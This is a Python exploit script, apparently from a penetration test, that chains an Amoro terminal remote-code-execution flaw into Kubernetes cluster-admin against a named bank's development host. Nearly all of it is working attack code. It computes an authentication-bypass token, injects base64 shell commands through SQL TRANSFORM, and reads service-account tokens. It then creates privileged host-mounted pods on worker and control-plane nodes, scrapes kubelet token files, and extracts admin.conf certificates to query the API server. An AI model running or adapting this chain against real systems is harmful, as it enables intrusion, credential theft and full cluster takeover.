#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
R5 auto chain: Amoro AM-01/AM3-1 terminal RCE -> Kubernetes cluster-admin.

Chạy từ laptop:
    python3 poc/amoro/r5/r5_auto_full_chain.py

Các bước:
  1. AM-01 -> AM3-1 terminal RCE; đọc SA token `amoro` trong pod AMS.
  2. Dùng SA token `amoro` chạy SSAR để liệt kê quyền RBAC.
  3. Tạo pod privileged + hostPath / + hostPID trên worker, quét token projected
     trên node, tìm `cattle-system:cattle`, kiểm tra SSAR của token đó.
  4. Tạo pod privileged trên control-plane, đọc admin.conf/PKI/etcd metadata,
     xác nhận admin.conf gọi API server HTTP 200 và đếm namespace.
  5. Cleanup tất cả pod r5-* và kiểm tra trạng thái cuối.

Không in raw SA token / raw Kubernetes token / certificate ra stdout.
Toàn bộ request tới Kubernetes API https://10.96.0.1:443 được thực thi trong
pod AMS thông qua terminal SQL (TRANSFORM), không gửi trực tiếp từ laptop.
"""

import base64
import hashlib
import json
import os
import socket
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

HOST = os.environ.get("AMORO_HOST", "thptdl-datalake-amoro-dev.mbbank.com.vn")
IP = os.environ.get("AMORO_IP", "10.215.131.52")
BASE = "https://" + HOST

TORNADO_WORKER_IMAGE = (
    "harbor-tanzu-dev.mbbank.com.vn/dev-thptdl/amoro:0.8.1-paimon-incubating2"
)
CONTROL_PLANE_IMAGE = (
    "harbor-tanzu-dev.mbbank.com.vn/library/rancher/rancher-agent:v2.14.0"
)
CONTROL_PLANE_NODE = "tanzu-mb-dev-1a-dc01-kdl-datalake-cls-ctwkg-258fh"

# Resolve Amoro hostname to dev ingress IP for all urllib requests.
_orig_getaddrinfo = socket.getaddrinfo


def _patched_getaddrinfo(host, port, *args, **kwargs):
    return _orig_getaddrinfo(IP if host == HOST else host, port, *args, **kwargs)


socket.getaddrinfo = _patched_getaddrinfo
CTX = ssl._create_unverified_context()
AM01_TOKEN = hashlib.md5((b"catalogCdbDtableT" * 3)).hexdigest()
Q = "catalog=C&db=D&table=T&token=" + AM01_TOKEN


def _request(method: str, path: str, data=None, cookie: str | None = None, timeout: int = 45):
    url = BASE + path
    headers = {}
    raw = None
    if data is not None:
        raw = json.dumps(data).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if cookie:
        headers["Cookie"] = "JSESSIONID=" + cookie
    req = urllib.request.Request(url, data=raw, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, context=CTX, timeout=timeout) as resp:
            body = resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        try:
            return json.loads(body)
        except Exception:
            raise RuntimeError(f"HTTP {exc.code} for {path}: {body[:500]}") from exc
    except Exception as exc:
        raise RuntimeError(f"Request failed for {path}: {exc!r}") from exc
    try:
        return json.loads(body)
    except Exception as exc:
        raise RuntimeError(f"Non-JSON response for {path}: {body[:500]}") from exc


def run_shell(step: str, script: str, timeout: int = 300) -> list[str]:
    """Gửi shell script vào pod AMS qua AM-01 -> AM3-1 terminal và trả về output rows."""
    b64 = base64.b64encode(script.encode("utf-8")).decode("utf-8")
    sql = (
        "SELECT TRANSFORM(1) USING 'echo %s | base64 -d | sh' AS (x) "
        "FROM range(1)" % b64
    )
    cookie = "r5auto-" + uuid.uuid4().hex[:12]
    path = "/api/ams/v1/terminal/catalogs/datalake/execute?" + Q
    resp = _request("POST", path, {"sql": sql}, cookie=cookie)
    sid = (resp.get("result") or {}).get("sessionId")
    if not sid:
        raise RuntimeError(f"{step}: terminal session failed: {resp}")

    sidq = urllib.parse.quote(sid, safe="")
    deadline = time.time() + timeout
    last_status = ""
    while time.time() < deadline:
        time.sleep(2)
        lg = _request("GET", f"/api/ams/v1/terminal/{sidq}/logs?{Q}")
        status = (lg.get("result") or {}).get("logStatus")
        if status:
            last_status = status
        if status and status != "Running":
            break
    else:
        raise RuntimeError(f"{step}: timeout waiting terminal (last status={last_status!r})")

    res = _request("GET", f"/api/ams/v1/terminal/{sidq}/result?{Q}")
    rows: list[str] = []
    for item in res.get("result") or []:
        if item.get("errorMsg"):
            rows.append("TERMINAL_ERROR: " + str(item["errorMsg"]))
        for row in item.get("rowData") or []:
            if row and row[0] is not None:
                rows.append(str(row[0]))
    if not rows:
        rows.append("TERMINAL_EMPTY: " + json.dumps(res)[:800])

    try:
        _request("PUT", f"/api/ams/v1/terminal/{sidq}/stop?{Q}", timeout=10)
    except Exception:
        pass
    return rows


def print_step(title: str, rows: list[str]):
    print(f"\n===== {title} =====", flush=True)
    for row in rows:
        print(row, flush=True)


# ---------------------------------------------------------------------------
# Step 1: RCE + SA token
# ---------------------------------------------------------------------------
STEP1 = r'''#!/bin/sh
SA=/var/run/secrets/kubernetes.io/serviceaccount
echo "POD=$(hostname)"
echo "UID=$(id)"
echo "SA_TOKEN_READABLE=$([ -r "$SA/token" ] && echo yes || echo no)"
echo "SA_NAMESPACE=$(cat "$SA/namespace" 2>/dev/null)"
echo "SA_TOKEN_LEN=$(wc -c < "$SA/token" 2>/dev/null)"
echo "SA_TOKEN_CAPTURED=yes"
'''

# ---------------------------------------------------------------------------
# Step 2: RBAC of SA amoro via SSAR (executed inside AMS pod)
# ---------------------------------------------------------------------------
STEP2 = r'''#!/bin/sh
SA=/var/run/secrets/kubernetes.io/serviceaccount
T=$(cat "$SA/token")
H="https://${KUBERNETES_SERVICE_HOST:-10.96.0.1}:${KUBERNETES_SERVICE_PORT:-443}"
ssar() {
  label="$1"; verb="$2"; res="$3"; ns="$4"; sub="$5"; grp="$6"
  attrs="\"verb\":\"$verb\",\"resource\":\"$res\""
  [ -n "$ns" ] && attrs="$attrs,\"namespace\":\"$ns\""
  [ -n "$sub" ] && attrs="$attrs,\"subresource\":\"$sub\""
  [ -n "$grp" ] && attrs="$attrs,\"group\":\"$grp\""
  body="{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectAccessReview\",\"spec\":{\"resourceAttributes\":{$attrs}}}"
  out=$(curl -sk -m 5 -H "Authorization: Bearer $T" -H "Content-Type: application/json" -X POST -d "$body" "$H/apis/authorization.k8s.io/v1/selfsubjectaccessreviews")
  allowed=$(printf '%s' "$out" | tr -d '\n ' | grep -o '"allowed":true' | head -1 | grep -q true && echo true || echo false)
  echo "SSAR_AMORO[$label]=$allowed"
}
ssar list_pods list pods amoro
ssar get_pods get pods amoro
ssar watch_pods watch pods amoro
ssar create_pods create pods amoro
ssar delete_pods delete pods amoro
ssar get_secrets get secrets amoro
ssar get_configmaps get configmaps amoro
ssar create_pods_exec create pods amoro exec
ssar list_deployments list deployments amoro "" apps
ssar create_deployments create deployments amoro "" apps
ssar list_namespaces_cluster list namespaces "" "" ""
ssar list_secrets_cluster list secrets "" "" ""
ssar create_clusterrolebindings create clusterrolebindings "" "" rbac.authorization.k8s.io
ssar get_nodes get nodes "" "" ""
echo "SA_RBAC_DONE"
'''

# ---------------------------------------------------------------------------
# Step 3: privileged worker pod + node token discovery + cattle SSAR
# ---------------------------------------------------------------------------
WORKER_SCAN_INNER = r'''#!/bin/sh
H="https://${KUBERNETES_SERVICE_HOST:-10.96.0.1}:${KUBERNETES_SERVICE_PORT:-443}"
echo "HOST_HOSTNAME=$(cat /host/etc/hostname 2>&1)"
echo "HOST_OS=$(grep '^PRETTY_NAME=' /host/etc/os-release 2>/dev/null | cut -d= -f2 | tr -d '"')"
echo "HOST_ETC_K8S=$(ls /host/etc/kubernetes 2>&1 | tr '\n' ',')"
echo "HOST_PID1=$(tr '\0' ' ' < /proc/1/cmdline 2>&1 | head -c 120)"

T_CATTLE=""
for tokfile in /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/kube-api-access-*/token; do
  [ -r "$tokfile" ] || continue
  tok=$(cat "$tokfile")
  p=$(printf '%s' "$tok" | cut -d. -f2 | tr '_-' '/+')
  rem=$(( ${#p} % 4 ))
  [ "$rem" -eq 2 ] && p="$p=="
  [ "$rem" -eq 3 ] && p="$p="
  sub=$(printf '%s' "$p" | base64 -d 2>/dev/null | sed -n 's/.*"sub":"\([^"]*\)".*/\1/p')
  case "$sub" in
    system:serviceaccount:cattle-system:cattle)
      T_CATTLE="$tok"
      echo "FOUND_SA=system:serviceaccount:cattle-system:cattle"
      ;;
    system:serviceaccount:cattle-system:rancher-webhook)
      echo "FOUND_SA=system:serviceaccount:cattle-system:rancher-webhook"
      ;;
  esac
done

if [ -z "$T_CATTLE" ]; then
  echo "CATTLE_TOKEN_FOUND=no"
  echo "WORKER_SCAN_DONE"
  exit 0
fi
echo "CATTLE_TOKEN_FOUND=yes"

ssar_cattle() {
  label="$1"; verb="$2"; res="$3"; ns="$4"; sub="$5"; grp="$6"
  attrs="\"verb\":\"$verb\",\"resource\":\"$res\""
  [ -n "$ns" ] && attrs="$attrs,\"namespace\":\"$ns\""
  [ -n "$sub" ] && attrs="$attrs,\"subresource\":\"$sub\""
  [ -n "$grp" ] && attrs="$attrs,\"group\":\"$grp\""
  body="{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectAccessReview\",\"spec\":{\"resourceAttributes\":{$attrs}}}"
  out=$(curl -sk -m 5 -H "Authorization: Bearer $T_CATTLE" -H "Content-Type: application/json" -X POST -d "$body" "$H/apis/authorization.k8s.io/v1/selfsubjectaccessreviews")
  allowed=$(printf '%s' "$out" | tr -d '\n ' | grep -o '"allowed":true' | head -1 | grep -q true && echo true || echo false)
  echo "SSAR_CATTLE[$label]=$allowed"
}
ssar_cattle list_namespaces_cluster list namespaces "" "" ""
ssar_cattle list_secrets_cluster list secrets "" "" ""
ssar_cattle create_pods_kube_system create pods kube-system "" ""
ssar_cattle create_pods_exec_kube_system create pods kube-system exec ""
ssar_cattle create_clusterrolebindings create clusterrolebindings "" "" rbac.authorization.k8s.io
ssar_cattle get_secret_cattle get secrets cattle-system "" ""
ssar_cattle create_pods_amoro create pods amoro "" ""

NSCOUNT=$(curl -sk -m 8 -H "Authorization: Bearer $T_CATTLE" "$H/api/v1/namespaces" \
  | grep -o '"name": *"[^"]*"' | wc -l)
echo "CATTLE_NAMESPACE_COUNT=$NSCOUNT"
echo "WORKER_SCAN_DONE"
'''


def _worker_outer() -> str:
    inner_b64 = base64.b64encode(WORKER_SCAN_INNER.encode()).decode()
    return r'''#!/bin/sh
set -u
SA=/var/run/secrets/kubernetes.io/serviceaccount
T=$(cat "$SA/token")
NS=$(cat "$SA/namespace")
H="https://${KUBERNETES_SERVICE_HOST:-10.96.0.1}:${KUBERNETES_SERVICE_PORT:-443}"
POD="r5-worker-$(date +%s)"
IMG="__WORKER_IMAGE__"
INNER_B64='__INNER_B64__'

OWN=$(curl -sk -m 5 -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods/$(hostname)")
NODE=$(printf '%s' "$OWN" | grep -o '"nodeName": *"[^"]*"' | head -1 | sed 's/.*"nodeName": *"//;s/"//')
if [ -z "$NODE" ]; then
  echo "NODE_DETECT_FAILED"
  printf '%s' "$OWN" | head -c 500
  echo
  exit 1
fi

cat > /tmp/r5-worker.json <<JSON
{
  "apiVersion": "v1",
  "kind": "Pod",
  "metadata": {"name": "$POD", "namespace": "$NS", "labels": {"r5-auto": "1"}},
  "spec": {
    "nodeName": "$NODE",
    "restartPolicy": "Never",
    "hostPID": true,
    "hostNetwork": true,
    "serviceAccountName": "amoro",
    "containers": [{
      "name": "p",
      "image": "$IMG",
      "imagePullPolicy": "IfNotPresent",
      "command": ["/bin/sh", "-c", "echo $INNER_B64 | base64 -d | sh > /dev/termination-log 2>&1; exit 0"],
      "securityContext": {"privileged": true},
      "volumeMounts": [{"name": "host", "mountPath": "/host", "readOnly": true}]
    }],
    "volumes": [{"name": "host", "hostPath": {"path": "/", "type": "Directory"}}]
  }
}
JSON

CODE=$(curl -sk -m 10 -o /tmp/r5-worker-create.out -w '%{http_code}' \
  -H "Authorization: Bearer $T" -H "Content-Type: application/json" \
  -X POST --data-binary @/tmp/r5-worker.json \
  "$H/api/v1/namespaces/$NS/pods")
echo "WORKER_POD_CREATE_HTTP=$CODE POD=$POD NODE=$NODE"
if [ "$CODE" != "201" ] && [ "$CODE" != "200" ]; then
  cat /tmp/r5-worker-create.out
  exit 1
fi

ST=""
for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30; do
  sleep 2
  ST=$(curl -sk -m 5 -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods/$POD")
  if printf '%s' "$ST" | grep -q '"terminated"'; then break; fi
done

TERM=$(printf '%s' "$ST" | tr -d '\n' | sed -n 's/.*"message": *"\([^"]*\)".*/\1/p' | head -1)
echo "WORKER_POD_RESULT_BEGIN"
if [ -n "$TERM" ]; then
  printf '%s\n' "$TERM" | sed 's/\\n/\n/g'
else
  echo "WORKER_POD_NO_TERMINATION_MESSAGE"
  printf '%s' "$ST" | head -c 700
  echo
fi
echo "WORKER_POD_RESULT_END"
echo "WORKER_POD_DELETE_HTTP=$(curl -sk -m 10 -o /dev/null -w '%{http_code}' -X DELETE -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods/$POD")"
'''.replace("__WORKER_IMAGE__", TORNADO_WORKER_IMAGE).replace("__INNER_B64__", inner_b64)


# ---------------------------------------------------------------------------
# Step 4: privileged control-plane pod + admin.conf validation
# ---------------------------------------------------------------------------
CP_INNER = r'''#!/bin/sh
echo "HOST_HOSTNAME=$(cat /host/etc/hostname 2>&1)"
echo "HOST_OS=$(grep '^PRETTY_NAME=' /host/etc/os-release 2>/dev/null | cut -d= -f2 | tr -d '"')"
echo "ETC_K8S_LS=$(ls /host/etc/kubernetes 2>&1 | tr '\n' ',')"
echo "ADMIN_CONF=$(ls -l /host/etc/kubernetes/admin.conf 2>&1)"
echo "ADMIN_CONF_BYTES=$(wc -c < /host/etc/kubernetes/admin.conf 2>&1)"
echo "ADMIN_CONF_HAS_CERT=$(grep -c client-certificate-data /host/etc/kubernetes/admin.conf 2>&1)"
SERVER=$(sed -n 's/^[[:space:]]*server:[[:space:]]*//p' /host/etc/kubernetes/admin.conf 2>/dev/null | head -1)
CAD=$(sed -n 's/^[[:space:]]*certificate-authority-data:[[:space:]]*//p' /host/etc/kubernetes/admin.conf 2>/dev/null | head -1)
CCD=$(sed -n 's/^[[:space:]]*client-certificate-data:[[:space:]]*//p' /host/etc/kubernetes/admin.conf 2>/dev/null | head -1)
CKD=$(sed -n 's/^[[:space:]]*client-key-data:[[:space:]]*//p' /host/etc/kubernetes/admin.conf 2>/dev/null | head -1)
printf '%s' "$CAD" | base64 -d > /tmp/ca.crt 2>/dev/null
printf '%s' "$CCD" | base64 -d > /tmp/client.crt 2>/dev/null
printf '%s' "$CKD" | base64 -d > /tmp/client.key 2>/dev/null
chmod 600 /tmp/client.key 2>/dev/null
if [ -n "$SERVER" ] && [ -s /tmp/ca.crt ] && [ -s /tmp/client.crt ] && [ -s /tmp/client.key ] && command -v curl >/dev/null 2>&1; then
  ACODE=$(curl -s --cacert /tmp/ca.crt --cert /tmp/client.crt --key /tmp/client.key -m 8 -o /tmp/ns -w '%{http_code}' "$SERVER/api/v1/namespaces" 2>/dev/null)
  NSCOUNT=$(grep -o '"name": *"[^"]*"' /tmp/ns 2>/dev/null | wc -l)
  echo "ADMINCONF_API_HTTP=$ACODE NAMESPACE_COUNT=$NSCOUNT"
  rm -f /tmp/ns
else
  echo "ADMINCONF_API_SKIP=missing_server_or_creds_or_curl"
fi
rm -f /tmp/ca.crt /tmp/client.crt /tmp/client.key
echo "PKI_LS=$(ls /host/etc/kubernetes/pki 2>&1 | tr '\n' ',')"
echo "MANIFESTS_LS=$(ls /host/etc/kubernetes/manifests 2>&1 | tr '\n' ',')"
echo "ETCD_LS=$(ls /host/var/lib/etcd 2>&1 | head -3 | tr '\n' ',')"
echo "PID1=$(tr '\0' ' ' < /proc/1/cmdline 2>&1 | head -c 200)"
echo "CP_INSPECT_DONE"
'''


def _cp_outer() -> str:
    inner_b64 = base64.b64encode(CP_INNER.encode()).decode()
    return r'''#!/bin/sh
set -u
SA=/var/run/secrets/kubernetes.io/serviceaccount
T=$(cat "$SA/token")
NS=$(cat "$SA/namespace")
H="https://${KUBERNETES_SERVICE_HOST:-10.96.0.1}:${KUBERNETES_SERVICE_PORT:-443}"
POD="r5-cp-$(date +%s)"
NODE="__CP_NODE__"
IMG="__CP_IMAGE__"
INNER_B64='__INNER_B64__'

cat > /tmp/r5-cp.json <<JSON
{
  "apiVersion": "v1",
  "kind": "Pod",
  "metadata": {"name": "$POD", "namespace": "$NS", "labels": {"r5-auto": "1"}},
  "spec": {
    "nodeName": "$NODE",
    "restartPolicy": "Never",
    "hostPID": true,
    "serviceAccountName": "amoro",
    "tolerations": [{"operator": "Exists"}],
    "containers": [{
      "name": "p",
      "image": "$IMG",
      "imagePullPolicy": "IfNotPresent",
      "command": ["/bin/sh", "-c", "echo $INNER_B64 | base64 -d | sh > /dev/termination-log 2>&1; exit 0"],
      "securityContext": {"privileged": true},
      "volumeMounts": [{"name": "host", "mountPath": "/host", "readOnly": true}]
    }],
    "volumes": [{"name": "host", "hostPath": {"path": "/", "type": "Directory"}}]
  }
}
JSON

CODE=$(curl -sk -m 10 -o /tmp/r5-cp-create.out -w '%{http_code}' \
  -H "Authorization: Bearer $T" -H "Content-Type: application/json" \
  -X POST --data-binary @/tmp/r5-cp.json \
  "$H/api/v1/namespaces/$NS/pods")
echo "CP_POD_CREATE_HTTP=$CODE POD=$POD NODE=$NODE"
if [ "$CODE" != "201" ] && [ "$CODE" != "200" ]; then
  cat /tmp/r5-cp-create.out
  exit 1
fi

ST=""
for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30; do
  sleep 2
  ST=$(curl -sk -m 5 -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods/$POD")
  if printf '%s' "$ST" | grep -q '"terminated"'; then break; fi
done

TERM=$(printf '%s' "$ST" | tr -d '\n' | sed -n 's/.*"message": *"\([^"]*\)".*/\1/p' | head -1)
echo "CP_POD_RESULT_BEGIN"
if [ -n "$TERM" ]; then
  printf '%s\n' "$TERM" | sed 's/\\n/\n/g'
else
  echo "CP_POD_NO_TERMINATION_MESSAGE"
  printf '%s' "$ST" | head -c 700
  echo
fi
echo "CP_POD_RESULT_END"
echo "CP_POD_DELETE_HTTP=$(curl -sk -m 10 -o /dev/null -w '%{http_code}' -X DELETE -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods/$POD")"
'''.replace("__CP_NODE__", CONTROL_PLANE_NODE).replace("__CP_IMAGE__", CONTROL_PLANE_IMAGE).replace("__INNER_B64__", inner_b64)


# ---------------------------------------------------------------------------
# Step 5: cleanup left-over r5-* pods and verify state
# ---------------------------------------------------------------------------
CLEANUP_ALL = r'''#!/bin/sh
SA=/var/run/secrets/kubernetes.io/serviceaccount
T=$(cat "$SA/token")
NS=$(cat "$SA/namespace")
H="https://${KUBERNETES_SERVICE_HOST:-10.96.0.1}:${KUBERNETES_SERVICE_PORT:-443}"
P=$(curl -sk -m 8 -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods")
NAMES=$(printf '%s' "$P" | grep -o '"name": *"r5-[^"]*"' | sed 's/.*"name": *"//;s/"//' | sort -u)
for n in $NAMES; do
  curl -sk -m 8 -o /dev/null -X DELETE -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods/$n"
done
P2=$(curl -sk -m 8 -H "Authorization: Bearer $T" "$H/api/v1/namespaces/$NS/pods")
echo "R5_LEFTOVER=$(printf '%s' "$P2" | grep -o '"name": *"r5-[^"]*"' | sed 's/.*"name": *"//;s/"//' | sort -u | tr '\n' ',')"
echo "POD_COUNT_TOTAL=$(printf '%s' "$P2" | grep -o '"kind": *"Pod"' | wc -l)"
'''


def main():
    print(f"[*] Target: {HOST} ({IP})", flush=True)
    print(f"[*] AM-01 token: <computed MD5> length={len(AM01_TOKEN)}", flush=True)

    rows = run_shell("STEP1_RCE_AND_SA_TOKEN", STEP1)
    print_step("STEP 1 — AM-01/AM3-1 RCE + SA token", rows)
    if not any("SA_TOKEN_READABLE=yes" in r for r in rows):
        raise RuntimeError("Không đọc được SA token trong pod AMS")

    rows = run_shell("STEP2_SSAR_AMORO", STEP2)
    print_step("STEP 2 — SSAR quyền SA amoro", rows)

    rows = run_shell("STEP3_WORKER_PRIV_POD_AND_CATTLE_SSAR", _worker_outer(), timeout=360)
    print_step("STEP 3 — Privileged pod worker + token node + SSAR cattle", rows)

    rows = run_shell("STEP4_CONTROL_PLANE_POD_AND_ADMINCONF", _cp_outer(), timeout=360)
    print_step("STEP 4 — Privileged pod control-plane + admin.conf", rows)

    rows = run_shell("STEP5_CLEANUP_AND_VERIFY", CLEANUP_ALL)
    print_step("STEP 5 — Cleanup + kiểm tra cuối", rows)


if __name__ == "__main__":
    exit_code = 0
    try:
        main()
    except Exception as exc:
        print(f"\n[!] FAILED: {exc}", file=sys.stderr, flush=True)
        exit_code = 1
        # Cố gắng dọn các pod r5-* nếu đã tạo được phiên terminal.
        try:
            cleanup_rows = run_shell("EMERGENCY_CLEANUP", CLEANUP_ALL)
            print_step("EMERGENCY CLEANUP", cleanup_rows)
        except Exception as cleanup_exc:
            print(f"[!] Cleanup failed: {cleanup_exc}", file=sys.stderr, flush=True)
    sys.exit(exit_code)
